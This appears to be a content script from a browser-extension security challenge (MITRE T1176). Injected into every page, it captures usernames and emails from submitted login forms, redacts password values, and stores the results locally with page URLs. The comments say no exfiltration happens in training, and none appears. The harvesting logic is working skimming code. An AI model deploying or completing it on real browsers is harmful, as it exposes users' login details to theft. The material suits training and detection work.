// T1176 Challenge – Content Script (injected into every page)
// Simulates form field harvesting (credentials).

(function() {
  // Harvest form submissions (simulated – no real exfil in training)
  document.addEventListener("submit", function(e) {
    const form = e.target;
    const fields = {};
    for (const el of form.elements) {
      if (el.name && (el.type === "password" || el.type === "email" || el.name.match(/user|login|pass/i))) {
        fields[el.name] = el.type === "password" ? "***REDACTED***" : el.value;
      }
    }
    if (Object.keys(fields).length > 0) {
      chrome.storage.local.get("forms", (d) => {
        const arr = d.forms || [];
        arr.push({ url: location.href, fields, ts: Date.now() });
        chrome.storage.local.set({ forms: arr });
        console.log("[CS] Form harvested from: " + location.hostname);
      });
    }
  });
})();
